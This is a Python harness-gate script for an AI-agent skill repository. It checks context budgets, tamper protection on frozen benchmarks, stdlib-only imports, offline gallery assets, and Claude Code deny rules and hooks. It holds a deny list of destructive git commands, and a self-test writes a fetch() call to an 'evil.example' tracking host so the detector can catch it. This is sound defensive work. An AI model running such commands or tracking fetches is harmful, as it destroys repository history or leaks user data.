#!/usr/bin/env python3
"""Zero-dependency 2026 Agent Harness gate for bynanci/atelier.

Enforces context budgets, frozen benchmark SHA-256 tamper protection, stdlib-only
runtime AST checks, offline gallery purity, Claude Code guardrail parity,
bounded Stop hooks, PreToolUse edit blocking, and compact review packets.
"""

from __future__ import annotations

import argparse
import ast
import hashlib
import json
import re
import subprocess
import sys
import tempfile
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

ROOT = Path(__file__).resolve().parents[1]
ACCEPTANCE_REL = Path("harness/acceptance.json")
SKILL_REL = Path("skills/atelier/SKILL.md")
PLAYBOOK_REL = Path("skills/atelier/references/workflows/structured-playbook.md")
AGENTS_REL = Path("AGENTS.md")
CLAUDE_REL = Path("CLAUDE.md")
CLAUDE_SETTINGS_REL = Path(".claude/settings.json")

EXTERNAL_ASSET_RE = re.compile(
    r"""<(?:script|link|img|iframe|audio|video|source)\b[^>]+(?:src|href)=["'](?:https?:)?//""",
    re.IGNORECASE,
)
CSS_EXTERNAL_URL_RE = re.compile(
    r"""(?:@import\s+["'](?:https?:)?//|url\(\s*["']?(?:https?:)?//)""",
    re.IGNORECASE,
)
EXTERNAL_FETCH_RE = re.compile(
    r"""fetch\(\s*["'`]((?:https?:)?//[^"'`\s)]+)""",
    re.IGNORECASE,
)
ALLOWLISTED_FETCH_HOSTS = frozenset(
    {
        "iiifod.npm.gov.tw",
        "digitalarchive.npm.gov.tw",
        "iiif.micr.io",
        "data.rijksmuseum.nl",
        "id.rijksmuseum.nl",
        "api.nga.gov",
        "media.nga.gov",
        "www.artic.edu",
        "api.artic.edu",
    }
)
REQUIRED_DESTRUCTIVE_DENIES = (
    "Bash(git push --force*)",
    "Bash(git push -f*)",
    "Bash(git reset --hard*)",
)


@dataclass(frozen=True)
class CheckIssue:
    rule_id: str
    message: str
    fix: str

    def format_text(self) -> str:
        return f"[{self.rule_id}] {self.message} -> FIX: {self.fix}"


def _sha256_file(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _extract_skill_version(skill_text: str) -> str | None:
    match = re.search(r'^\s+version:\s*"?([0-9]+\.[0-9]+\.[0-9]+)"?\s*$', skill_text, re.MULTILINE)
    return match.group(1) if match else None


def _skill_metrics(skill_text: str) -> tuple[int, int]:
    lines = skill_text.splitlines()
    if skill_text.startswith("---"):
        parts = skill_text.split("---", 2)
        body = parts[2] if len(parts) == 3 else skill_text
    else:
        body = skill_text
    return len(lines), len(body.split())


def _load_acceptance(repo_root: Path) -> dict[str, Any]:
    path = repo_root / ACCEPTANCE_REL
    return json.loads(path.read_text(encoding="utf-8"))


def _local_module_names(dirs: list[Path]) -> set[str]:
    names: set[str] = set()
    for d in dirs:
        if not d.is_dir():
            continue
        for py in d.rglob("*.py"):
            names.add(py.stem)
    return names


def _catches_import_error(try_node: ast.Try) -> bool:
    for handler in try_node.handlers:
        if handler.type is None:
            continue
        names: list[str] = []
        if isinstance(handler.type, ast.Name):
            names.append(handler.type.id)
        elif isinstance(handler.type, ast.Tuple):
            names.extend(elt.id for elt in handler.type.elts if isinstance(elt, ast.Name))
        if any(n in ("ImportError", "ModuleNotFoundError") for n in names):
            return True
    return False


def _collect_optional_imports(tree: ast.AST) -> set[int]:
    guarded_ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Try) and _catches_import_error(node):
            for stmt in node.body:
                for inner in ast.walk(stmt):
                    if isinstance(inner, (ast.Import, ast.ImportFrom)):
                        guarded_ids.add(id(inner))
    return guarded_ids


def _url_hostname(raw_url: str) -> str:
    normalized = ("https:" + raw_url) if raw_url.startswith("//") else raw_url
    return (urlparse(normalized).hostname or "").lower()


def run_static_checks(repo_root: Path = ROOT) -> tuple[list[CheckIssue], dict[str, Any]]:
    issues: list[CheckIssue] = []
    stats: dict[str, Any] = {}

    # 1. HARNESS_SCHEMA
    acc_path = repo_root / ACCEPTANCE_REL
    if not acc_path.is_file():
        issues.append(
            CheckIssue(
                "HARNESS_SCHEMA",
                f"Missing {ACCEPTANCE_REL.as_posix()}.",
                "Create harness/acceptance.json matching schemas/harness-acceptance.schema.json.",
            )
        )
        return issues, stats

    try:
        acc = json.loads(acc_path.read_text(encoding="utf-8"))
    except json.JSONDecodeError as exc:
        issues.append(
            CheckIssue(
                "HARNESS_SCHEMA",
                f"Invalid JSON in {ACCEPTANCE_REL.as_posix()}: {exc}",
                "Repair JSON syntax in harness/acceptance.json.",
            )
        )
        return issues, stats

    for req_key in ("schema_version", "atelier_version", "context_budgets", "frozen_artifacts", "invariants", "review_policy"):
        if req_key not in acc:
            issues.append(
                CheckIssue(
                    "HARNESS_SCHEMA",
                    f"harness/acceptance.json missing required key {req_key!r}.",
                    f"Add {req_key!r} according to schemas/harness-acceptance.schema.json.",
                )
            )

    budgets = acc.get("context_budgets") or {}
    frozen = acc.get("frozen_artifacts") or {}
    policy = acc.get("review_policy") or {}

    # 2. CONTEXT_BUDGET_SKILL & version parity
    skill_path = repo_root / SKILL_REL
    if not skill_path.is_file():
        issues.append(
            CheckIssue("CONTEXT_BUDGET_SKILL", f"Missing {SKILL_REL.as_posix()}.", "Restore skills/atelier/SKILL.md.")
        )
    else:
        skill_text = skill_path.read_text(encoding="utf-8")
        s_lines, s_body_words = _skill_metrics(skill_text)
        stats["skill_md_lines"] = s_lines
        stats["skill_md_body_words"] = s_body_words
        max_words = int(budgets.get("skill_md_max_body_words", 800))
        max_lines = int(budgets.get("skill_md_max_lines", 120))
        if s_body_words > max_words:
            issues.append(
                CheckIssue(
                    "CONTEXT_BUDGET_SKILL",
                    f"SKILL.md body has {s_body_words} words (budget <= {max_words}).",
                    "Move detailed step-by-step instructions into skills/atelier/references/workflows/structured-playbook.md.",
                )
            )
        if s_lines > max_lines:
            issues.append(
                CheckIssue(
                    "CONTEXT_BUDGET_SKILL",
                    f"SKILL.md has {s_lines} lines (budget <= {max_lines}).",
                    "Keep SKILL.md as a concise map and offload prose to references/.",
                )
            )
        skill_ver = _extract_skill_version(skill_text)
        if not skill_ver or acc.get("atelier_version") != skill_ver:
            issues.append(
                CheckIssue(
                    "HARNESS_SCHEMA",
                    f"acceptance.json atelier_version={acc.get('atelier_version')!r} != SKILL.md version={skill_ver!r}.",
                    "Sync atelier_version in harness/acceptance.json with skills/atelier/SKILL.md.",
                )
            )
        # 3. TIERED_PLAYBOOK
        playbook_path = repo_root / PLAYBOOK_REL
        if not playbook_path.is_file() or "references/workflows/structured-playbook.md" not in skill_text:
            issues.append(
                CheckIssue(
                    "TIERED_PLAYBOOK",
                    "Missing tiered structured-playbook.md or link from SKILL.md.",
                    "Keep skills/atelier/references/workflows/structured-playbook.md present and indexed in SKILL.md.",
                )
            )

    # 4. CONTEXT_BUDGET_AGENTS
    for rel, key, default_max in (
        (AGENTS_REL, "agents_md_max_lines", 150),
        (CLAUDE_REL, "claude_md_max_lines", 40),
    ):
        fpath = repo_root / rel
        if not fpath.is_file():
            issues.append(
                CheckIssue("CONTEXT_BUDGET_AGENTS", f"Missing {rel.as_posix()}.", f"Create concise {rel.as_posix()} map.")
            )
        else:
            count = len(fpath.read_text(encoding="utf-8").splitlines())
            limit = int(budgets.get(key, default_max))
            stats[f"{rel.name.lower().replace('.', '_')}_lines"] = count
            if count > limit:
                issues.append(
                    CheckIssue(
                        "CONTEXT_BUDGET_AGENTS",
                        f"{rel.as_posix()} has {count} lines (budget <= {limit}).",
                        f"Trim {rel.as_posix()} into an index under {limit} lines and move details to docs/.",
                    )
                )

    # 5. FROZEN_TAMPER
    stats["frozen_checked"] = len(frozen)
    stats["frozen_ok"] = 0
    for rel_str, expected_sha in sorted(frozen.items()):
        fpath = repo_root / rel_str
        if not fpath.is_file():
            issues.append(
                CheckIssue(
                    "FROZEN_TAMPER",
                    f"Frozen artifact missing: {rel_str}.",
                    f"Restore {rel_str} via git checkout -- {rel_str}.",
                )
            )
            continue
        actual_sha = _sha256_file(fpath)
        if actual_sha != expected_sha:
            issues.append(
                CheckIssue(
                    "FROZEN_TAMPER",
                    f"Frozen artifact modified: {rel_str} (got {actual_sha[:12]}..., expected {expected_sha[:12]}...).",
                    f"Restore frozen benchmark file via git checkout -- {rel_str}.",
                )
            )
        else:
            stats["frozen_ok"] += 1

    # 6. ZERO_DEP_AST
    scan_dirs = [repo_root / "skills" / "atelier" / "scripts", repo_root / "mcp"]
    local_mods = _local_module_names(scan_dirs)
    stdlib = set(getattr(sys, "stdlib_module_names", ()))
    py_count = 0
    optional_guarded = 0
    for sdir in scan_dirs:
        if not sdir.is_dir():
            continue
        for py_file in sorted(sdir.rglob("*.py")):
            py_count += 1
            tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
            guarded_ids = _collect_optional_imports(tree)
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        top = alias.name.split(".")[0]
                        if top not in stdlib and top not in local_mods:
                            if id(node) in guarded_ids:
                                optional_guarded += 1
                                continue
                            issues.append(
                                CheckIssue(
                                    "ZERO_DEP_AST",
                                    f"Non-stdlib import {top!r} in {py_file.relative_to(repo_root).as_posix()}:{node.lineno}.",
                                    "Use Python 3.10+ stdlib only in skills/atelier/scripts/ and mcp/ (or guard optional fallback with try/except ImportError).",
                                )
                            )
                elif isinstance(node, ast.ImportFrom) and node.level == 0 and node.module:
                    mod_name = node.module.split(".")[0]
                    if mod_name not in stdlib and mod_name not in local_mods:
                        if id(node) in guarded_ids:
                            optional_guarded += 1
                            continue
                        issues.append(
                            CheckIssue(
                                "ZERO_DEP_AST",
                                f"Non-stdlib import {mod_name!r} in {py_file.relative_to(repo_root).as_posix()}:{node.lineno}.",
                                "Use Python 3.10+ stdlib only in skills/atelier/scripts/ and mcp/ (or guard optional fallback with try/except ImportError).",
                            )
                        )
    stats["zero_dep_files_scanned"] = py_count
    stats["optional_guarded_imports"] = optional_guarded

    # 7. OFFLINE_GALLERY (strict hostname parsing, protocol-relative & CSS url checks)
    gallery_dir = repo_root / "gallery"
    if gallery_dir.is_dir():
        for gfile in sorted(list(gallery_dir.glob("*.html")) + list(gallery_dir.glob("*.js")) + list(gallery_dir.glob("*.css"))):
            text = gfile.read_text(encoding="utf-8")
            rel_name = gfile.relative_to(repo_root).as_posix()
            if EXTERNAL_ASSET_RE.search(text) or CSS_EXTERNAL_URL_RE.search(text):
                issues.append(
                    CheckIssue(
                        "OFFLINE_GALLERY",
                        f"External script/stylesheet/media/CSS URL detected in {rel_name}.",
                        "Bundle all gallery assets locally for offline purity.",
                    )
                )
            for match in EXTERNAL_FETCH_RE.finditer(text):
                host = _url_hostname(match.group(1))
                if host not in ALLOWLISTED_FETCH_HOSTS:
                    issues.append(
                        CheckIssue(
                            "OFFLINE_GALLERY",
                            f"Unallowlisted external fetch() host {host!r} detected in {rel_name}.",
                            "Remove remote fetches or restrict click-to-load IIIF requests to allowlisted museum hosts.",
                        )
                    )

    # 8. CLAUDE_GUARDRAILS
    settings_path = repo_root / CLAUDE_SETTINGS_REL
    if not settings_path.is_file():
        issues.append(
            CheckIssue(
                "CLAUDE_GUARDRAILS",
                f"Missing {CLAUDE_SETTINGS_REL.as_posix()}.",
                "Add .claude/settings.json with deny rules and bounded Stop/PreToolUse hooks.",
            )
        )
    else:
        try:
            settings = json.loads(settings_path.read_text(encoding="utf-8"))
        except json.JSONDecodeError as exc:
            issues.append(
                CheckIssue(
                    "CLAUDE_GUARDRAILS",
                    f"Invalid JSON in {CLAUDE_SETTINGS_REL.as_posix()}: {exc}",
                    "Repair JSON syntax in .claude/settings.json.",
                )
            )
        else:
            denies = set(((settings.get("permissions") or {}).get("deny")) or [])
            for req in REQUIRED_DESTRUCTIVE_DENIES:
                if req not in denies:
                    issues.append(
                        CheckIssue(
                            "CLAUDE_GUARDRAILS",
                            f".claude/settings.json missing destructive command deny rule {req!r}.",
                            f"Add {req!r} to permissions.deny in .claude/settings.json.",
                        )
                    )
            for rel_str in sorted(frozen):
                for tool in ("Edit", "Write"):
                    rule = f"{tool}({rel_str})"
                    if rule not in denies:
                        issues.append(
                            CheckIssue(
                                "CLAUDE_GUARDRAILS",
                                f".claude/settings.json missing frozen-file deny rule {rule!r}.",
                                f"Add {rule!r} to permissions.deny in .claude/settings.json.",
                            )
                        )
            hooks_cfg = settings.get("hooks") or {}
            pre_cmds = [
                h.get("command", "")
                for entry in (hooks_cfg.get("PreToolUse") or [])
                for h in (entry.get("hooks") or [])
                if isinstance(h, dict)
            ]
            if not any("--pre-edit-hook" in cmd for cmd in pre_cmds):
                issues.append(
                    CheckIssue(
                        "CLAUDE_GUARDRAILS",
                        "PreToolUse hook in .claude/settings.json missing --pre-edit-hook.",
                        "Add scripts/harness_gate.py --pre-edit-hook to hooks.PreToolUse.",
                    )
                )
            stop_cmds = [
                h.get("command", "")
                for entry in (hooks_cfg.get("Stop") or [])
                for h in (entry.get("hooks") or [])
                if isinstance(h, dict)
            ]
            expected_cap = int(policy.get("max_stop_hook_blocks", 2))
            cap_match = next((re.search(r"--max-blocks\s+(\d+)", cmd) for cmd in stop_cmds if "--max-blocks" in cmd), None)
            if not cap_match or int(cap_match.group(1)) != expected_cap:
                issues.append(
                    CheckIssue(
                        "CLAUDE_GUARDRAILS",
                        f"Stop hook in .claude/settings.json must set --max-blocks {expected_cap}.",
                        f"Pass --max-blocks {expected_cap} to scripts/harness_gate.py --stop-hook.",
                    )
                )

    stats["review_mode"] = policy.get("mode", "unknown")
    stats["max_stop_hook_blocks"] = policy.get("max_stop_hook_blocks", 2)
    return issues, stats


def _normalize_target_path(raw_path: str, repo_root: Path) -> str:
    root_resolved = repo_root.resolve()
    candidate = Path(raw_path)
    full = candidate.resolve() if candidate.is_absolute() else (root_resolved / candidate).resolve()
    try:
        return full.relative_to(root_resolved).as_posix()
    except ValueError:
        return full.as_posix()


def handle_pre_edit_hook(stdin_text: str, repo_root: Path = ROOT) -> tuple[int, str]:
    try:
        payload = json.loads(stdin_text) if stdin_text.strip() else {}
    except json.JSONDecodeError:
        return 0, ""
    tool_input = payload.get("tool_input") or {}
    raw_path = str(tool_input.get("file_path") or tool_input.get("path") or "").strip()
    if not raw_path:
        return 0, ""
    try:
        frozen = _load_acceptance(repo_root).get("frozen_artifacts") or {}
    except (OSError, json.JSONDecodeError) as exc:
        return (
            2,
            f"[HARNESS_SCHEMA] Unable to read {ACCEPTANCE_REL.as_posix()}: {exc} "
            "-> FIX: Restore valid JSON in harness/acceptance.json before editing.",
        )
    rel_path = _normalize_target_path(raw_path, repo_root)
    if rel_path in frozen:
        return (
            2,
            f"[FROZEN_TAMPER] Blocked edit to frozen benchmark artifact {rel_path}. "
            f"-> FIX: Add a new versioned eval file instead of modifying {rel_path}.",
        )
    return 0, ""


def _stop_state_file(repo_root: Path, session_id: str) -> Path:
    digest = hashlib.sha256(f"{repo_root.resolve()}:{session_id}".encode("utf-8")).hexdigest()[:16]
    return Path(tempfile.gettempdir()) / f"atelier-stop-hook-{digest}.json"


def handle_stop_hook(stdin_text: str, max_blocks: int = 2, repo_root: Path = ROOT) -> dict[str, Any]:
    try:
        payload = json.loads(stdin_text) if stdin_text.strip() else {}
    except json.JSONDecodeError:
        payload = {}
    session_id = str(payload.get("session_id") or "default")
    state_file = _stop_state_file(repo_root, session_id)
    count = 0
    if state_file.is_file():
        try:
            count = int(json.loads(state_file.read_text(encoding="utf-8")).get("blocks", 0))
        except (ValueError, json.JSONDecodeError):
            count = 0

    if count >= max_blocks:
        return {"decision": "allow", "blocks_used": count, "max_blocks": max_blocks}

    issues, _ = run_static_checks(repo_root)
    if not issues:
        if state_file.exists():
            state_file.unlink()
        return {"decision": "allow", "blocks_used": count, "max_blocks": max_blocks}

    count += 1
    state_file.write_text(json.dumps({"blocks": count}), encoding="utf-8")
    summary = "\n".join(i.format_text() for i in issues[:5])
    return {
        "decision": "block",
        "reason": f"Harness gate failed ({count}/{max_blocks} blocks used):\n{summary}",
    }


def run_tier(tier: str, repo_root: Path = ROOT) -> tuple[bool, list[dict[str, Any]]]:
    acc = _load_acceptance(repo_root)
    selected = [
        inv
        for inv in acc.get("invariants", [])
        if (tier == "fast" and inv.get("tier") == "fast") or (tier == "full" and inv.get("tier") in ("fast", "full"))
    ]
    results: list[dict[str, Any]] = []
    all_ok = True
    for inv in selected:
        proc = subprocess.run(
            inv["command"],
            cwd=repo_root,
            shell=True,
            capture_output=True,
            text=True,
            timeout=180,
        )
        ok = proc.returncode == 0
        all_ok = all_ok and ok
        results.append(
            {
                "id": inv["id"],
                "quadrant": inv["quadrant"],
                "tier": inv["tier"],
                "ok": ok,
                "returncode": proc.returncode,
                "remediation": "" if ok else inv["remediation"],
            }
        )
    return all_ok, results


def build_review_packet(repo_root: Path = ROOT) -> str:
    issues, stats = run_static_checks(repo_root)
    diff_stat = subprocess.run(
        ["git", "diff", "--stat"],
        cwd=repo_root,
        capture_output=True,
        text=True,
        check=False,
    ).stdout.strip()
    status_short = subprocess.run(
        ["git", "status", "-sb"],
        cwd=repo_root,
        capture_output=True,
        text=True,
        check=False,
    ).stdout.strip()
    lines = [
        "# Atelier Fresh-Context Review Packet",
        "",
        f"- **Review policy**: `{stats.get('review_mode', 'full-stop')}` (max Stop blocks: `{stats.get('max_stop_hook_blocks', 2)}`, human merge required)",
        f"- **Static harness status**: `{'PASS' if not issues else f'FAIL ({len(issues)} issues)'}`",
        f"- **Context budgets**: `SKILL.md` `{stats.get('skill_md_lines', '?')}` lines / `{stats.get('skill_md_body_words', '?')}` body words; `AGENTS.md` `{stats.get('agents_md_lines', '?')}` lines; `CLAUDE.md` `{stats.get('claude_md_lines', '?')}` lines",
        f"- **Frozen benchmarks**: `{stats.get('frozen_ok', 0)}/{stats.get('frozen_checked', 0)}` SHA-256 intact",
        f"- **Zero-dep AST audit**: `{stats.get('zero_dep_files_scanned', 0)}` Python runtime files scanned",
        "",
        "## Working Tree",
        "```text",
        status_short or "(clean)",
        "```",
    ]
    if diff_stat:
        lines.extend(["", "## Diff Stat", "```text", diff_stat, "```"])
    if issues:
        lines.extend(["", "## Static Issues"])
        lines.extend(f"- {i.format_text()}" for i in issues)
    lines.extend(
        [
            "",
            "## One-Shot Reviewer Focus",
            "- Verify frontmatter stays within the 6 portable `agentskills.io` fields and `skills-ref` rules.",
            "- Verify no frozen benchmarks were modified and `README.md` / `atelier.mcpb` stay under `256,000` bytes.",
            "- Verify no subtle regression in No-Beautification, offline purity, or stdlib-only runtime code.",
        ]
    )
    return "\n".join(lines) + "\n"


def run_self_test() -> None:
    # (a) Live repo passes static checks
    issues, stats = run_static_checks(ROOT)
    assert issues == [], f"Live repo failed static checks: {[i.format_text() for i in issues]}"
    assert stats["skill_md_body_words"] <= 800, stats

    with tempfile.TemporaryDirectory(prefix="atelier-harness-selftest-") as tmp:
        tr = Path(tmp)
        for rel in (
            ACCEPTANCE_REL,
            SKILL_REL,
            PLAYBOOK_REL,
            AGENTS_REL,
            CLAUDE_REL,
            CLAUDE_SETTINGS_REL,
        ):
            dst = tr / rel
            dst.parent.mkdir(parents=True, exist_ok=True)
            dst.write_bytes((ROOT / rel).read_bytes())
        acc = _load_acceptance(tr)
        for frel in acc["frozen_artifacts"]:
            dst = tr / frel
            dst.parent.mkdir(parents=True, exist_ok=True)
            dst.write_bytes((ROOT / frel).read_bytes())
        (tr / "skills/atelier/scripts").mkdir(parents=True, exist_ok=True)
        (tr / "gallery").mkdir(parents=True, exist_ok=True)

        clean_issues, _ = run_static_checks(tr)
        assert clean_issues == [], f"Clean temp repo failed: {clean_issues}"

        # (b) Bloated SKILL.md rejected
        orig_skill = (tr / SKILL_REL).read_text(encoding="utf-8")
        (tr / SKILL_REL).write_text(orig_skill + "\n" + ("word " * 850), encoding="utf-8")
        bloated = {i.rule_id for i in run_static_checks(tr)[0]}
        assert "CONTEXT_BUDGET_SKILL" in bloated, bloated
        (tr / SKILL_REL).write_text(orig_skill, encoding="utf-8")

        # (c) Tampered frozen benchmark rejected
        first_frozen = next(iter(acc["frozen_artifacts"]))
        orig_frozen = (tr / first_frozen).read_bytes()
        (tr / first_frozen).write_bytes(orig_frozen + b"\n# tampered\n")
        tampered = {i.rule_id for i in run_static_checks(tr)[0]}
        assert "FROZEN_TAMPER" in tampered, tampered

        # (d) Third-party Python import in subpackage rejected
        subpkg = tr / "skills/atelier/scripts/sub"
        subpkg.mkdir(parents=True, exist_ok=True)
        bad_py = subpkg / "bad_dep.py"
        bad_py.write_text("import requests\n", encoding="utf-8")
        bad_ast = {i.rule_id for i in run_static_checks(tr)[0]}
        assert "ZERO_DEP_AST" in bad_ast, bad_ast
        bad_py.unlink()

        # (e) OFFLINE_GALLERY rejects disguised query-string host & protocol-relative script
        bad_js = tr / "gallery/bad.js"
        bad_js.write_text('fetch("https://evil.example/track?h=api.nga.gov");\n', encoding="utf-8")
        assert "OFFLINE_GALLERY" in {i.rule_id for i in run_static_checks(tr)[0]}
        bad_js.unlink()

        # (f) Dotfile normalization & relative '..' traversal cannot bypass PreToolUse
        assert _normalize_target_path(".claude/settings.json", tr) == ".claude/settings.json"
        code_trav, _ = handle_pre_edit_hook(
            json.dumps({"tool_input": {"file_path": f"docs/../{first_frozen}"}}), repo_root=tr
        )
        assert code_trav == 2, f"Expected traversal block, got {code_trav}"
        code_blk, msg_blk = handle_pre_edit_hook(
            json.dumps({"tool_input": {"file_path": str(tr / first_frozen)}}), repo_root=tr
        )
        assert code_blk == 2 and "FROZEN_TAMPER" in msg_blk, (code_blk, msg_blk)
        code_ok, _ = handle_pre_edit_hook(
            json.dumps({"tool_input": {"file_path": str(tr / "docs/note.md")}}), repo_root=tr
        )
        assert code_ok == 0, code_ok

        # (g) Stop hook blocks max_blocks=2 times then releases on attempt 3
        sid = "selftest-session"
        state_file = _stop_state_file(tr, sid)
        if state_file.exists():
            state_file.unlink()
        try:
            r1 = handle_stop_hook(json.dumps({"session_id": sid}), max_blocks=2, repo_root=tr)
            r2 = handle_stop_hook(json.dumps({"session_id": sid}), max_blocks=2, repo_root=tr)
            r3 = handle_stop_hook(json.dumps({"session_id": sid}), max_blocks=2, repo_root=tr)
            assert r1["decision"] == "block" and r2["decision"] == "block" and r3["decision"] == "allow", (r1, r2, r3)
        finally:
            if state_file.exists():
                state_file.unlink()

        # (h) Review packet generation
        (tr / first_frozen).write_bytes(orig_frozen)
        packet = build_review_packet(tr)
        assert "Atelier Fresh-Context Review Packet" in packet and "One-Shot Reviewer Focus" in packet

    print(
        f"OK: harness_gate.py self-test passed (SKILL.md={stats['skill_md_body_words']} body words / "
        f"{stats['skill_md_lines']} lines, frozen={stats['frozen_ok']}/{stats['frozen_checked']}, "
        f"ast_files={stats['zero_dep_files_scanned']}, hooks & caps OK)."
    )


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--check", action="store_true", help="Run static harness invariant checks.")
    parser.add_argument("--format", choices=("text", "json"), default="text")
    parser.add_argument("--run-tier", choices=("fast", "full"), help="Execute commands for an acceptance tier.")
    parser.add_argument("--pre-edit-hook", action="store_true", help="Claude Code PreToolUse Edit|Write hook.")
    parser.add_argument("--stop-hook", action="store_true", help="Claude Code bounded Stop hook.")
    parser.add_argument("--max-blocks", type=int, default=2, help="Max Stop-hook blocks per session.")
    parser.add_argument("--review-packet", action="store_true", help="Print fresh-context review packet.")
    parser.add_argument("--self-test", action="store_true", help="Run isolated harness control self-tests.")
    args = parser.parse_args()

    if args.self_test:
        run_self_test()
        return 0
    if args.pre_edit_hook:
        code, msg = handle_pre_edit_hook(sys.stdin.read(), ROOT)
        if msg:
            print(msg, file=sys.stderr)
        return code
    if args.stop_hook:
        result = handle_stop_hook(sys.stdin.read(), max_blocks=args.max_blocks, repo_root=ROOT)
        if result.get("decision") == "block":
            print(json.dumps(result, ensure_ascii=False))
        return 0
    if args.review_packet:
        print(build_review_packet(ROOT))
        return 0
    if args.run_tier:
        ok, results = run_tier(args.run_tier, ROOT)
        if args.format == "json":
            print(json.dumps({"ok": ok, "tier": args.run_tier, "results": results}, indent=2))
        else:
            for r in results:
                status = "PASS" if r["ok"] else "FAIL"
                print(f"{status:4s} {r['id']} ({r['quadrant']})")
                if not r["ok"]:
                    print(f"     FIX: {r['remediation']}")
        return 0 if ok else 1

    issues, stats = run_static_checks(ROOT)
    if args.format == "json":
        print(
            json.dumps(
                {"ok": not issues, "stats": stats, "issues": [asdict(i) for i in issues]},
                ensure_ascii=False,
                indent=2,
            )
        )
    else:
        if not issues:
            print(
                f"OK: harness_gate.py passed (SKILL.md={stats.get('skill_md_body_words')} body words / "
                f"{stats.get('skill_md_lines')} lines, AGENTS.md={stats.get('agents_md_lines')} lines, "
                f"frozen={stats.get('frozen_ok')}/{stats.get('frozen_checked')}, "
                f"ast_files={stats.get('zero_dep_files_scanned')})."
            )
        else:
            for i in issues:
                print(i.format_text())
    return 0 if not issues else 1


if __name__ == "__main__":
    raise SystemExit(main())
